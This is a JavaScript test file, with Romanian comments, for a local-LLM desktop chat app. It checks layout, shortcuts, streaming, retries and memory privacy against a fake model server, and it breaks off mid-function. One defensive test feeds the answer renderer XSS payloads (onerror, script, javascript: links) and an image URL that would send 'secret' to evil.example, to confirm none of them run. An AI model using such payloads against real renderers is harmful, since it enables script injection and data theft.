// Testele de interfață (./tests/run.sh ux): fiecare stare a aplicației, în fereastra mică (3 lățimi) și în cea mare
// (2 mărimi), cu captură (tests/.build/ux-shots) și verificări automate de layout. Modelul e fals (tests/fakellm.py).
// Doar date sintetice.

const fakeLLM = o => fetch(API + "/__script", { method: "POST", body: JSON.stringify(o) });
const fakeModels = o => fetch(API + "/__models", { method: "POST", body: JSON.stringify(o) });
const uxShot = async name => { await ttSleep(260); await native("__shot", { name }); await ttSleep(120); };
const uxSize = async (w, h, full) => { await native("__size", { w, h, full }); await ttSleep(380); };
const SIZES = [["s520", 520, 0, false], ["s760", 760, 0, false], ["s1200", 1200, 0, false], ["f1000", 1000, 700, true], ["f1400", 1400, 900, true]];

const LONG_MD = `## Plan de călătorie: 3 zile în Lisabona

Lisabona e potrivită pentru un weekend lung [1]. Mai jos ai un **plan zi cu zi**, cu costuri estimate și sfaturi [2].

### Ziua 1: Baixa și Alfama
1. Dimineața: Praça do Comércio și Rua Augusta.
2. Prânz: *pastéis de bacalhau* la o tasca locală.
3. După-amiaza: tramvaiul 28 până la Castelo de São Jorge.

> Sfat: cumpără cardul Viva Viagem din prima zi; o călătorie costă ~1,80 €.

### Costuri estimate

| Categorie | Pe zi | Total (3 zile) |
|---|---|---|
| Cazare (hotel 3★, cameră dublă, mic dejun inclus) | 95 € | 285 € |
| Mâncare | 40 € | 120 € |
| Transport | 8 € | 24 € |
| Muzee și intrări | 20 € | 60 € |

### Un script pentru buget

\`\`\`python
costs = {"cazare": 285, "mancare": 120, "transport": 24, "muzee": 60}
total = sum(costs.values())
print(f"Total: {total} € ({total / 3:.0f} € pe zi) — un rând foarte lung ca să vedem derularea orizontală a codului în fereastra mică")
\`\`\`

- Link oficial: [visitlisboa.com](https://www.visitlisboa.com)
- Un URL lung fără spații: https://example.com/a/very/long/path/that/should/wrap/or/scroll/instead/of/breaking/the/layout/1234567890

Ziua 2 și ziua 3 continuă cu Belém (Mănăstirea Jerónimos, Turnul Belém) și Sintra (Palácio da Pena) [3].`;
const SOURCES = [
  { title: "Visit Lisboa — official tourism site with a very long title that should be cut nicely", url: "https://www.visitlisboa.com/en", content: "Lisbon guide" },
  { title: "Lisbon on a budget", url: "https://www.example.org/lisbon-budget", content: "Costs" },
  { title: "Sintra day trip", url: "https://travel.example.net/sintra", content: "Pena" },
];
const PX = (w, h, c) => { const k = document.createElement("canvas"); k.width = w; k.height = h; const g = k.getContext("2d"); g.fillStyle = c; g.fillRect(0, 0, w, h); g.fillStyle = "#fff"; g.fillRect(w / 4, h / 4, w / 2, h / 2); return k.toDataURL("image/jpeg", .8); };

/* ---------- verificări de layout ---------- */
function uxVisible(el) {
  const r = el.getBoundingClientRect(); if (!r.width || !r.height) return false;
  for (let p = el; p; p = p.parentElement) { const cs = getComputedStyle(p); if (cs.display === "none" || cs.visibility === "hidden" || +cs.opacity < .05) return false; }
  return true;
}
function uxClip(el) {
  const r = el.getBoundingClientRect(); let { top, bottom, left, right } = r;
  for (let p = el.parentElement; p; p = p.parentElement) {
    const cs = getComputedStyle(p);
    if (/(auto|scroll|hidden)/.test(cs.overflowX + cs.overflowY)) { const q = p.getBoundingClientRect(); top = Math.max(top, q.top); bottom = Math.min(bottom, q.bottom); left = Math.max(left, q.left); right = Math.min(right, q.right); }
  }
  return { top, bottom, left, right };
}
const uxName = el => (el.id ? "#" + el.id + " " : "") + (el.dataset?.tip || el.getAttribute?.("aria-label") || el.title || el.textContent || el.placeholder || el.tagName).trim().replace(/\s+/g, " ").slice(0, 40);
function rgba(s) { const m = s.match(/[\d.]+/g) || [0, 0, 0, 0]; return [+m[0], +m[1], +m[2], m[3] == null ? 1 : +m[3]]; }
function lum([r, g, b]) { const f = c => { c /= 255; return c <= .03928 ? c / 12.92 : ((c + .055) / 1.055) ** 2.4; }; return .2126 * f(r) + .7152 * f(g) + .0722 * f(b); }
function over(top, bot) { const a = top[3]; return [0, 1, 2].map(i => top[i] * a + bot[i] * (1 - a)).concat(1); }
function bgOf(el) {
  const layers = [];
  for (let p = el; p; p = p.parentElement) { const c = rgba(getComputedStyle(p).backgroundColor); if (c[3] > 0) layers.push(c); if (c[3] >= 1) break; }
  let base = [14, 14, 16, 1];                         // fereastra: html rgba(8,8,9,.86) peste blur întunecat
  for (const l of layers.reverse()) base = over(l, base);
  return base;
}
function uxIssues() {
  const W = innerWidth, H = innerHeight, out = [];
  for (const el of document.querySelectorAll("button, a[href], input, textarea, select, summary, [data-page]")) {
    if (!uxVisible(el) || el.closest("#tip")) continue;
    if (!$("lb").hidden && !el.closest("#lb")) continue;            // fereastra cu poza mărită acoperă intenționat restul
    const c = uxClip(el); if (c.bottom - c.top < 6 || c.right - c.left < 6) continue;     // derulat în afara zonei vizibile
    const r = el.getBoundingClientRect();
    if (c.left < -1 || c.right > W + 1 || c.bottom > H + 1) out.push("outside the window: " + uxName(el));
    const cx = (Math.max(c.left, 0) + Math.min(c.right, W)) / 2, cy = (Math.max(c.top, 0) + Math.min(c.bottom, H)) / 2;
    const hit = document.elementFromPoint(cx, cy);
    if (hit && hit !== el && !el.contains(hit) && !hit.contains(el) && hit.id !== "tip") out.push("covered: " + uxName(el) + " ← " + uxName(hit));
    if (el.matches("button, [data-page]") && (r.width < 20 || r.height < 18)) out.push(`small click target ${Math.round(r.width)}×${Math.round(r.height)}: ` + uxName(el));
    const txt = el.textContent.replace(/\s+/g, "").length;
    if (el.matches("button") && txt <= 2) {               // butoanele-iconiță: hover → descrierea rapidă (#tip) apare
      el.dispatchEvent(new MouseEvent("mouseover", { bubbles: true }));
      const tip = $("tip"); if (tip.hidden || !tip.textContent.trim()) out.push("icon without a fast tooltip: " + uxName(el));
      hideTip(); if (el.title) out.push("slow native tooltip: " + uxName(el));
    }
  }
  for (const el of document.querySelectorAll("body *")) {
    if (!el.childNodes.length || !uxVisible(el) || el.closest("pre, .tbody, #tip, svg, table, .sr")) continue;
    const own = [...el.childNodes].some(n => n.nodeType === 3 && n.textContent.trim());
    if (!own) continue;
    const cs = getComputedStyle(el);
    if (el.scrollWidth > el.clientWidth + 2 && /hidden|clip/.test(cs.overflowX) && cs.textOverflow !== "ellipsis") out.push("text cut without …: " + uxName(el));
    if (el.getBoundingClientRect().right > W + 1 && !el.closest("pre, table, .sources, .gal")) out.push("text past the right edge: " + uxName(el));
    const fg = rgba(cs.color), bg = bgOf(el), f = over(fg, bg), L1 = lum(f), L2 = lum(bg);
    const ratio = (Math.max(L1, L2) + .05) / (Math.min(L1, L2) + .05), big = parseFloat(cs.fontSize) >= 18;
    if (ratio < (big ? 3 : 4.5) && !el.closest("button:disabled")) out.push(`low contrast ${ratio.toFixed(1)}:1: ` + uxName(el));
  }
  return [...new Set(out)];
}
// rulează starea în toate mărimile; adună problemele (pe mărimi) și le raportează
async function uxMatrix(name, setup, { sizes = SIZES, teardown } = {}) {
  const found = {};
  for (const [tag, w, h, full] of sizes) {
    await uxSize(w, h || undefined, full);
    await setup(full);
    await ttSleep(200);
    await uxShot(`${name}-${tag}`);
    for (const i of uxIssues()) (found[i] ||= []).push(tag);
    if (teardown) await teardown();
  }
  await uxSize(760, undefined, false);
  (window.__UX ||= {})[name] = found;
  uxPending.push(...Object.entries(found).map(([i, t]) => `${name}: ${i} [${t.join(",")}]`));
}
// un caz: toate stările lui rulează până la capăt, apoi raportează tot ce a găsit
let uxPending = [];
const ttx = (name, fn) => tt(name, async () => {
  uxPending = []; await fn();
  if (uxPending.length) throw new Error(uxPending.length + " issue(s): " + uxPending.join(" | "));
}, { timeout: 180 });
const freshAll = async () => {
  ttFresh(); noteCtx(null); setWindow("", "", 0); flashMsg = null; clearTimeout(flashT); hideTip();
  for (const [o, c] of [[histOpen, closeHist], [actsOpen, closeActs], [memOpen, closeMem], [tasksOpen, closeTasks]]) if (o) c();
  if (keysOpen) toggleKeys(false); $("thinkbar").hidden = true; $("lb").hidden = true; document.body.classList.remove("drop");
  await fakeLLM({}); await fakeModels({ "qwen-9b": "loaded", "qwen-27b": "unloaded" }); await refresh(); paint();
};
async function answered(answer, opts = {}) {
  await fakeLLM({ answer, ...opts });
  await ttSend(opts.ask || "Fă-mi un plan pentru 3 zile în Lisabona, cu buget", opts.send || {});
}

/* ---------- stările ---------- */
ttx("ux: empty window", () => uxMatrix("empty", freshAll));
ttx("ux: status — server starting, loading, asleep, missing model", async () => {
  for (const [k, set] of [["down", () => { serverUp = false; }], ["loading", () => { statuses["qwen-9b"] = "loading"; }],
                          ["asleep", () => { statuses["qwen-9b"] = "sleeping"; }], ["missing", () => { delete statuses[state.model]; }]])
    await uxMatrix("status-" + k, async () => { await freshAll(); set(); paintStatus(); }, { sizes: [SIZES[0], SIZES[3]] });
});
ttx("ux: long question being typed", () => uxMatrix("typing", async () => {
  await freshAll(); q.value = "Am o întrebare lungă despre buget:\n" + "Cât costă un weekend în Lisabona dacă stau la hotel, mănânc în oraș și vizitez muzeele? ".repeat(6); grow();
}));
ttx("ux: long answer (markdown, table, code, links, sources)", () => uxMatrix("answer", async () => {
  await freshAll(); await ttFake("search", SOURCES); state.web = 1;
  await answered(LONG_MD);
}, { teardown: () => ttFake("search", []) }));
ttx("ux: thinking, then writing (mid-stream)", () => uxMatrix("streaming", async () => {
  await freshAll(); state.think = 1;
  await fakeLLM({ think: "Mă gândesc la buget, la cazare și la transport. ".repeat(40), answer: LONG_MD, delay_ms: 60, chunk: 6 });
  q.value = "Plan Lisabona"; send(); await ttSleep(1800);
}, { teardown: async () => { if (ctrl) ctrl.abort(); await ttSleep(200); } }));
ttx("ux: stopped answer", () => uxMatrix("stopped", async () => {
  await freshAll(); await fakeLLM({ answer: LONG_MD, delay_ms: 40, chunk: 8 });
  q.value = "Plan Lisabona"; const p = send(); await ttSleep(900); ctrl?.abort(); await p;
}));
ttx("ux: errors — server error, connection dropped mid-answer", async () => {
  const err = async o => { await freshAll(); await fakeLLM(o); q.value = "Plan Lisabona"; await send(); };
  await uxMatrix("error-500", () => err({ status: 500, error: "model crashed (fake)" }), { sizes: [SIZES[1], SIZES[3]] });
  await uxMatrix("error-cut", () => err({ answer: LONG_MD, cut_after: 200, delay_ms: 5 }), { sizes: [SIZES[1], SIZES[3]] });
});
ttx("ux: calendar and reminders cards", () => uxMatrix("cards", async () => {
  await freshAll();
  const add = c => { const t = { ask: "pune în calendar", answer: "", card: { status: "new", ...c } }; out.appendChild(cardEl(t)); out.classList.add("has"); fit(); };
  add({ kind: "event", title: "Cină cu echipa de la birou, la restaurantul din centru", start: "2026-12-18T19:30", end: "2026-12-18T22:00", allDay: false, location: "Str. Lungă 10, București", notes: "", alert: 30, warn: ["The time was converted from ET (7:30 p.m. ET)"] });
  add({ kind: "todo", items: [{ title: "Sun la bancă", due: "2026-12-16T09:00", on: true }, { title: "Trimit raportul trimestrial către contabilitate", due: "", on: true }], warn: [] });
}));
ttx("ux: photos only gallery + lightbox", async () => {
  const imgs = ["#3a6", "#36a", "#a63", "#a36", "#6a3", "#63a", "#333", "#999"].map((c, k) => ({ img: PX(320, 200, c), url: "https://example.com/p" + k, title: "Foto " + k }));
  await uxMatrix("photos", async () => { await freshAll(); await ttFake("search", imgs); state.web = 4; q.value = "poze cu Lisabona"; await send(); }, { teardown: () => ttFake("search", []) });
  await uxMatrix("lightbox", async () => { $("lb").querySelector("img").src = imgs[0].img; $("lb").hidden = false; }, { sizes: [SIZES[1], SIZES[3]], teardown: async () => { $("lb").hidden = true; } });
});
ttx("ux: attached context — selection, 8 images, window chip states", async () => {
  await uxMatrix("ctx-sel", async () => { await freshAll(); setContext("Bună ziua, vă rog să-mi confirmați întâlnirea de joi la ora 10. ".repeat(20), "Mail"); });
  await uxMatrix("ctx-imgs", async () => { await freshAll(); for (let k = 0; k < 8; k++) ctx.images.push(PX(400, 300, "#" + (k * 2 + 3) + "5" + (9 - k))); paintCtx(); }, { sizes: [SIZES[0], SIZES[3]] });
  await uxMatrix("ctx-window", async () => { await freshAll(); setWindow("Microsoft Outlook", "Re: Re: Fw: Bugetul pentru 2027 și planificarea trimestrului următor", 42); }, { sizes: [SIZES[0], SIZES[1], SIZES[3]] });
  await uxMatrix("ctx-error", async () => { await freshAll(); setWindow("Finder", "", 7); noteCtx("No Finder window is visible on this screen, so there's nothing to read", true); }, { sizes: [SIZES[0], SIZES[3]] });
});
ttx("ux: panels — history (many chats), memory, tasks, actions, shortcuts, thinking levels", async () => {
  for (let k = 0; k < 40; k++) await native("histSave", { id: "ux" + k, data: JSON.stringify({ id: "ux" + k, turns: [{ ask: "q" + k, answer: "a" }] }),
    meta: { title: k % 5 ? `Întrebarea ${k} despre buget` : "Un titlu foarte lung de conversație care nu încape pe un singur rând în listă, nici în fereastra mare", updated: Date.now() - k * 6 * 3600e3, model: "qwen-9b", n: k % 4 + 1, text: "q" } });
  await uxMatrix("panel-hist", async full => { await freshAll(); if (full) await sideRefresh(); else await openHist(); });
  await uxMatrix("panel-mem", async () => { await freshAll(); MEM = [{ t: "Locuiesc în București" }, { t: "Sunt avocat; prefer răspunsuri scurte, cu pașii numerotați" }, { t: "" }]; openMem(); }, { sizes: [SIZES[0], SIZES[1], SIZES[3]] });
  await uxMatrix("panel-tasks", async () => { await freshAll(); openTasks(); }, { sizes: [SIZES[0], SIZES[1], SIZES[3]] });
  await uxMatrix("panel-acts", async () => { await freshAll(); openActs(); }, { sizes: [SIZES[0], SIZES[1], SIZES[3]] });
  await uxMatrix("panel-keys", async () => { await freshAll(); toggleKeys(true); }, { sizes: [SIZES[0], SIZES[1], SIZES[3]] });
  await uxMatrix("panel-think", async () => { await freshAll(); $("think").click(); }, { sizes: [SIZES[0], SIZES[3]] });
});
ttx("ux: meeting bar and dictation", async () => {
  await uxMatrix("meeting", async () => {
    await freshAll(); meetStarted({ sources: ["mic", "sys"] });
    meetSeg({ t: 3, who: "them", text: "Bun, deci stabilim că lansarea se mută pe 15 ianuarie și Andreea pregătește bugetul până vineri." });
  }, { teardown: async () => { clearInterval(meet.timer); Object.assign(meet, { on: false, stopping: false, segs: [] }); paintMeet(); localStorage.removeItem("qcMeet"); } });
  await uxMatrix("dictation", async () => { await freshAll(); rec = true; altHold = true; paintMic(); paintStatus(); },
    { sizes: [SIZES[0], SIZES[3]], teardown: async () => { rec = false; altHold = false; paintMic(); paintStatus(); } });
});
ttx("ux: drag a file over the window", () => uxMatrix("drop", async () => { await freshAll(); document.body.classList.add("drop"); },
  { sizes: [SIZES[1], SIZES[3]], teardown: async () => document.body.classList.remove("drop") }));

/* ---------- fluxuri de interacțiune (tastatură, Stop, comutări, cazuri limită) ---------- */
const reqs = async () => (await (await fetch(API + "/__state")).json()).streams;
tt("flow: every shortcut in the ⌘/ list does what it says", async () => {
  await freshAll();
  key("1", { metaKey: true, code: "Digit1" }); ttEq([state.auto, state.model], [false, "qwen-9b"], "⌘1");
  key("2", { metaKey: true, code: "Digit2" }); ttEq([state.auto, state.model], [false, "qwen-27b"], "⌘2");
  key("0", { metaKey: true, code: "Digit0" }); ttOk(state.auto, "⌘0");
  const w0 = state.web; key("i", { metaKey: true }); ttOk(state.web !== w0, "⌘I");
  key("r", { metaKey: true }); ttEq(state.web, 3, "⌘R research on"); key("r", { metaKey: true }); ttOk(state.web !== 3, "⌘R off");
  key("p", { metaKey: true }); ttEq(state.web, 4, "⌘P"); key("p", { metaKey: true });
  const th = state.think; key("t", { metaKey: true }); ttOk(state.think !== th, "⌘T");
  state.think = 0; save(); paint();
  for (const [k, open, o] of [["y", () => histOpen, {}], [",", () => actsOpen, { code: "Comma" }], ["m", () => memOpen, {}], ["j", () => tasksOpen, {}], ["/", () => keysOpen, { code: "Slash" }]]) {
    key(k, { metaKey: true, ...o }); await ttSleep(150); ttOk(open(), "⌘" + k + " didn't open");
    key("Escape", { code: "Escape" }); await ttSleep(100); ttOk(!open(), "esc didn't close ⌘" + k);
  }
  await ttCalls(); key("e", { metaKey: true }); await ttSleep(300); ttOk(isFull, "⌘E → full");
  key("e", { metaKey: true }); await ttSleep(300); ttOk(!isFull, "⌘E → back");
  key("l", { metaKey: true }); ttHas(flashMsg, /Nothing to read/, "⌘L without a page explains why");
  q.value = "abc"; key("n", { metaKey: true }); ttEq(q.value, "", "⌘N clears");
  await ttCalls(); key("Escape", { code: "Escape" }); ttOk((await ttCalls()).some(c => c.cmd === "hide"), "esc with nothing open hides the small window");
});
tt("flow: ↵ twice fast or while answering → one request, and you're told why", async () => {
  await freshAll(); await fakeLLM({ answer: LONG_MD, delay_ms: 30, chunk: 10 });
  const n0 = await reqs();
  q.value = "Plan Lisabona"; key("Enter", { code: "Enter" }); key("Enter", { code: "Enter" });
  await ttSleep(400);
  q.value = "altă întrebare"; key("Enter", { code: "Enter" });
  ttHas(flashMsg, /Still answering/, "no feedback while answering");
  ttEq(q.value, "altă întrebare", "the new question was lost");
  await ttUntil(() => !busy, 20000, 100);
  ttEq((await reqs()) - n0, 1, "requests");
});
tt("flow: Stop mid-answer → marked Stopped, Try again gives the full answer", async () => {
  await freshAll(); await fakeLLM({ answer: LONG_MD, delay_ms: 30, chunk: 10 });
  q.value = "Plan Lisabona"; const p = send(); await ttSleep(700); key("Escape", { code: "Escape" }); await p;
  ttOk(!busy, "still busy"); ttOk(turns.at(-1)?.stopped, "not marked stopped");
  const b = out.querySelector("[data-retry]"); ttOk(b, "no Try again");
  await fakeLLM({ answer: "Răspuns complet." }); b.click();
  await ttUntil(() => !busy && turns.length === 2, 8000, 100);
  ttEq(turns.at(-1).answer, "Răspuns complet."); ttOk(!turns.at(-1).stopped && !out.querySelector("[data-retry]"), "retry state left over");
});
tt("flow: connection dropped mid-answer → Cut off + Try again", async () => {
  await freshAll(); await fakeLLM({ answer: LONG_MD, cut_after: 120 });
  q.value = "Plan Lisabona"; await send();
  ttOk(turns.at(-1)?.cut, "not marked as cut"); ttHas(out.querySelector(".meta").textContent, /Cut off/);
});
tt("flow: broken JSON line in the stream is skipped, answer complete", async () => {
  await freshAll(); await fakeLLM({ answer: "Unu doi trei patru cinci șase șapte opt.", broken: true, chunk: 5 });
  q.value = "numără"; await send();
  ttEq(turns.at(-1).answer, "Unu doi trei patru cinci șase șapte opt."); ttOk(!turns.at(-1).cut, "marked cut");
});
tt("flow: server error → readable message + Try again keeps the question", async () => {
  await freshAll(); await fakeLLM({ status: 500, error: "out of memory (fake)" });
  q.value = "Plan Lisabona"; await send();
  const e = out.querySelector(".err"); ttHas(e?.textContent, /couldn't answer: out of memory/); ttNot(e.textContent, /[{}"]/, "raw JSON");
  await fakeLLM({ answer: "Acum merge." }); e.querySelector(".retry").click();
  await ttUntil(() => !busy && turns.at(-1)?.answer === "Acum merge.", 8000, 100);
});
tt("flow: a stuck server — Stop works at once", async () => {
  await freshAll(); await fakeLLM({ answer: "x", hang_ms: 6000 });
  q.value = "Plan Lisabona"; const p = send(); await ttSleep(500);
  const t0 = performance.now(); key("Escape", { code: "Escape" }); await p;
  ttOk(performance.now() - t0 < 800, "Stop took " + Math.round(performance.now() - t0) + " ms"); ttOk(!busy, "busy");
  await ttSleep(6000);
});
tt("flow: ⌘N while answering → clean new chat, nothing leaks in later", async () => {
  await freshAll(); await fakeLLM({ answer: LONG_MD, delay_ms: 30, chunk: 10 });
  q.value = "Plan Lisabona"; send(); await ttSleep(600);
  key("n", { metaKey: true }); await ttSleep(1500);
  ttOk(!busy, "busy"); ttEq(turns.length, 0, "turns"); ttOk(!out.querySelector(".turn"), "old answer still painting");
});
tt("flow: small ↔ full while answering → answer finishes, saved, visible", async () => {
  await freshAll(); await fakeLLM({ answer: LONG_MD, delay_ms: 20, chunk: 12 });
  q.value = "Plan Lisabona"; const p = send(); await ttSleep(400);
  await native("full", { on: true }); await ttSleep(400); await native("full", { on: false }); await ttSleep(200); await native("full", { on: true });
  await p; ttOk(turns.at(-1)?.answer === LONG_MD, "answer incomplete");
  await ttUntil(() => $("hlist").querySelector(".hrow.cur"), 3000, 100).catch(() => { throw new Error("current chat not highlighted in the sidebar"); });
  await native("full", { on: false });
});
tt("flow: full window — answer follows while at the bottom; scrolling up stops it and shows ↓", async () => {
  await freshAll(); await uxSize(1000, 600, true);
  await fakeLLM({ answer: (LONG_MD + "\n\n").repeat(3), delay_ms: 15, chunk: 20 });
  q.value = "Plan Lisabona"; const p = send();
  await ttUntil(() => out.scrollHeight > out.clientHeight + 300, 15000, 100);
  // „urmărește” = ajunge jos în cel mult o jumătate de secundă (textul crește între cadre)
  await ttSleep(300); ttOk(await ttUntil(atBottom, 500, 20).then(() => true, () => false), "not following the answer");
  out.scrollTop = 0; out.dispatchEvent(new Event("scroll")); await ttSleep(500);
  ttOk(out.scrollTop < 50, "pulled back down while reading"); ttOk(!$("jump").hidden, "no ↓ Jump to latest");
  await uxShot("flow-jump-f1000");
  $("jump").click(); await ttSleep(300); ttOk(atBottom(), "jump didn't go to the end");
  await p; await uxSize(760, undefined, false);
});
tt("flow: delete the open chat from the list → next answer saves as a new chat", async () => {
  await freshAll(); await fakeLLM({ answer: "Unu." });
  q.value = "primul"; await send(); const id = convId; ttOk(id, "not saved");
  await openHist(); await ttSleep(200);
  $("hlist").querySelector(`.hrow[data-id="${id}"] [data-del]`).click(); await ttSleep(300);
  ttEq(convId, null, "deleted chat still current"); closeHist();
  await fakeLLM({ answer: "Doi." }); q.value = "al doilea"; await send();
  ttOk(convId && convId !== id, "saved into the deleted id");
});
tt("flow: huge paste, emoji and diacritics", async () => {
  await freshAll(); setContext("Ăîâșț 😀 — ".repeat(20000), "Notes");
  ttHas(ctxNote?.msg, /first 40,000 of 220,000/, "cut without telling");
  await fakeLLM({ answer: "Rezumat: ăîâșț 😀 👍🏽 ok." }); q.value = "rezumă 🙏"; await send();
  ttHas(out.querySelector(".turn:last-child .ans").textContent, /ăîâșț 😀 👍🏽/); ttHas(out.querySelector(".turn:last-child .ask").textContent, /rezumă 🙏/);
});
tt("flow: reminders card — a task without a due date stays without one", async () => {
  await freshAll();
  const t = { ask: "x", answer: "", card: { status: "new", kind: "todo", items: [{ title: "Fără termen", due: "", on: true }], warn: [] } };
  const el = cardEl(t); out.appendChild(el);
  ttOk(el.querySelector("[data-dd]") && el.querySelector("[data-d]").hidden, "empty date shown as a date");
  await ttCalls(); el.querySelector("[data-add]").click(); await ttUntil(() => t.card.status === "added", 3000);
  ttEq((await ttCalls()).find(c => c.cmd === "todoAdd").items[0].due, "", "a due date was invented");
});
tt("layout: the toolbar fits on one row from the minimum width (520) up", async () => {
  for (const w of [520, 600, 760]) {
    await uxSize(w, undefined, false); await freshAll();
    const tops = new Set([...document.querySelectorAll(".controls > *")].filter(uxVisible).map(e => Math.round(e.getBoundingClientRect().top / 8)));
    ttEq(tops.size, 1, "toolbar rows at " + w + " px");
  }
  await uxSize(760, undefined, false);
});
tt("flow: rename a chat from the list (✎ or double-click), esc cancels", async () => {
  await freshAll(); await fakeLLM({ answer: "Unu." }); q.value = "titlul vechi"; await send(); const id = convId;
  await native("full", { on: true }); await ttUntil(() => $("hlist").querySelector(`.hrow[data-id="${id}"]`), 3000, 100);
  $("hlist").querySelector(`.hrow[data-id="${id}"] [data-ren]`).click();
  let inp = $("hlist").querySelector(".ren"); ttOk(inp && document.activeElement === inp, "no edit box");
  inp.value = "Titlu nou ✨"; inp.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true }));
  await ttUntil(() => $("hlist").querySelector(`.hrow[data-id="${id}"] .t`)?.textContent === "Titlu nou ✨", 3000, 100);
  ttEq(JSON.parse(await native("histLoad", { id })).turns[0].title, "Titlu nou ✨", "not saved");
  $("hlist").querySelector(`.hrow[data-id="${id}"] .t`).dispatchEvent(new MouseEvent("dblclick", { bubbles: true }));
  inp = $("hlist").querySelector(".ren"); inp.value = "altceva"; inp.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }));
  await ttSleep(300); ttEq($("hlist").querySelector(`.hrow[data-id="${id}"] .t`).textContent, "Titlu nou ✨", "esc didn't cancel");
  ttOk(isFull, "esc in the rename box left the full window");
  await native("full", { on: false });
});
tt("speed: the prompt stays the same from one turn to the next (llama.cpp reuses the processed chat)", async () => {
  await freshAll(); MEM.length = 0; MEM.push({ t: "Locuiesc în Cluj", at: 1 }, { t: "Prefer răspunsuri scurte", at: 2 });
  await fakeLLM({ answer: "Primul răspuns." });
  q.value = "cum e vremea la mine azi în detaliu?"; await send();
  await fakeLLM({ answer: "Al doilea." });
  q.value = "și pune în calendar o plimbare mâine"; state.web = 0;
  q.value = "explică-mi pe scurt ce e un motor diesel"; await send();
  const st = await (await fetch(API + "/__state")).json(), [a, b] = st.sent.slice(-2);
  MEM.length = 0; saveMem();
  ttEq(b[0].content, a[0].content, "system prompt changed between turns");
  ttEq(JSON.stringify(b[1]), JSON.stringify(a[1]), "the first question was not re-sent exactly as before");
  ttHas(JSON.stringify(a[1]), /Cluj/, "memory relevant to the first question missing");
  ttNot(a[0].content, /Cluj|BACKGROUND/, "memory still in the system prompt");
});
tt("safety: HTML or scripts in an answer don't run and don't call out", async () => {
  await freshAll(); window.__pwn = 0;
  await fakeLLM({ answer: 'Test <img src=x onerror="window.__pwn=1"> <script>window.__pwn=2</script> [click](javascript:window.__pwn=3) ![x](https://evil.example/?d=secret) <a href="javascript:window.__pwn=4">a</a>' });
  q.value = "test"; await send(); await ttSleep(300);
  const ans = out.querySelector(".turn:last-child .ans");
  ttEq(window.__pwn, 0, "code from the answer ran");
  ttOk(!ans.querySelector("img, script, a[href^='javascript']"), "dangerous element rendered: " + ans.innerHTML.slice(0, 300));
  ans.querySelectorAll("a").forEach(x => x.click()); await ttSleep(200);
  ttEq(window.__pwn, 0, "a link ran code");
});
tt("speed: a long answer streams without re-rendering everything each frame", async () => {
  await freshAll();
  const para = k => `## Part ${k}\n\nThis is paragraph ${k} with **bold**, a [link](https://example.org/${k}) and some text to fill the line nicely.\n\n- item one\n- item two\n\n| a | b |\n|---|---|\n| ${k} | ${k * 2} |\n\n\`\`\`js\nlet x${k} = ${k};\n\`\`\`\n\n`;
  const long = Array.from({ length: 70 }, (_, k) => para(k + 1)).join("");    // ~20 000 de caractere
  await fakeLLM({ answer: long, chunk: 400 });
  let worst = 0; const om = window.md; let inFrame = 0;
  let depth = 0;
  window.md = (t, s) => { if (depth) return om(t, s); depth++; const a = performance.now(); try { return om(t, s); } finally { inFrame += performance.now() - a; depth--; } };
  const tick = () => { worst = Math.max(worst, inFrame); inFrame = 0; if (busy) requestAnimationFrame(tick); };
  q.value = "long"; const p = send(); requestAnimationFrame(tick); await p; window.md = om;
  const ans = out.querySelector(".turn:last-child .ans");
  ttEq(ans.querySelectorAll("h2").length, 70, "final render incomplete");
  const ref = document.createElement("div"); ref.innerHTML = md(long, []);
  const full = ref.innerHTML, got = ans.innerHTML; let k = 0; while (k < full.length && full[k] === got[k]) k++;
  ttOk(got === full, `final render differs from a full render at ${k}/${full.length}: got …${got.slice(k - 40, k + 80)}… want …${full.slice(k - 40, k + 80)}…`);
  ttOk(worst < 8, `markdown took ${worst.toFixed(1)} ms in one frame`);
  // un cadru spre finalul răspunsului: tot răspunsul refăcut (înainte) vs doar blocul în curs (acum), cu layout inclus
  const box = document.createElement("div"); box.className = "ans"; ans.after(box);
  const cut = long.length - 300, frame = f => { const a = performance.now(); f(); void box.offsetHeight; return performance.now() - a; };
  let oldMs = 0, newMs = 0; const st = mdStream();
  for (let k = 0; k < 5; k++) oldMs += frame(() => { box.innerHTML = md(long.slice(0, cut + k * 40), []); });
  box.innerHTML = ""; st.paint(box, long.slice(0, cut), []);
  for (let k = 0; k < 5; k++) newMs += frame(() => st.paint(box, long.slice(0, cut + k * 40), []));
  box.remove();
  ttOk(newMs < oldMs, `incremental (${(newMs / 5).toFixed(2)} ms) not faster than full (${(oldMs / 5).toFixed(2)} ms)`);
  return `markdown per frame ≤ ${worst.toFixed(1)} ms · one frame near the end of a 30k-char answer: ${(oldMs / 5).toFixed(2)} ms before → ${(newMs / 5).toFixed(2)} ms now`;
}, { timeout: 120 });
tt("privacy: memory facts sent beside a question never reach a web search query", async () => {
  await freshAll(); MEM.length = 0; MEM.push({ t: "Numele meu e Zamfir Testescu", at: 1 });
  await fakeLLM({ answer: "Salut, Zamfir.", aux: "query" });
  q.value = "cum mă cheamă pe mine?"; state.web = 0; await send();
  let seen = "";
  const of = window.fetch;
  window.fetch = (u, o) => { if (/completions/.test(u) && o?.body && !JSON.parse(o.body).stream) seen += o.body; return of(u, o); };
  try { state.web = 1; await fakeLLM({ answer: "Ok.", aux: "vremea azi" }); q.value = "și cum e vremea azi?"; await send(); }
  finally { window.fetch = of; MEM.length = 0; saveMem(); state.web = 0; }
  ttOk(seen.length > 0, "no helper call was made");
  ttNot(seen, /Testescu|NOTE FROM THE APP/, "memory reached a helper/search call");
});
tt("harness: code can still be run for tests despite the CSP (no eval in the page)", async () => {
  let blocked = false; try { new Function("return 1")(); } catch { blocked = true; }
  ttOk(blocked, "eval is allowed in the page (CSP missing?)");
  window.__runOut = undefined; await native("__run", { code: "function r(s){return [...s].reverse().join('')}\nreturn r('abc');" });
  await ttUntil(() => window.__runOut !== undefined, 5000, 50); ttEq(window.__runOut, "cba");
});

/* ---------- Gemini (server fals: nimic nu pleacă la Google) ---------- */
const FKEY = "TESTKEY-not-real-000000000000";
const SKEY = "TESTSECONDARY-not-real-000000000000";
const cloudSent = async () => (await (await fetch(API + "/__state")).json()).cloud || [];
async function cloudOn(over = {}) {
  await freshAll(); $("cloudbar").hidden = true;
  await fetch(API + "/__cloudclear", { method: "POST", body: "{}" }); await native("cloudKey", { set: FKEY });
  Object.assign(state, { cloud: "gemini-4-neon", web: 0, think: 0, auto: true }, over); save(); paint();
}
const cloudOff = async () => {
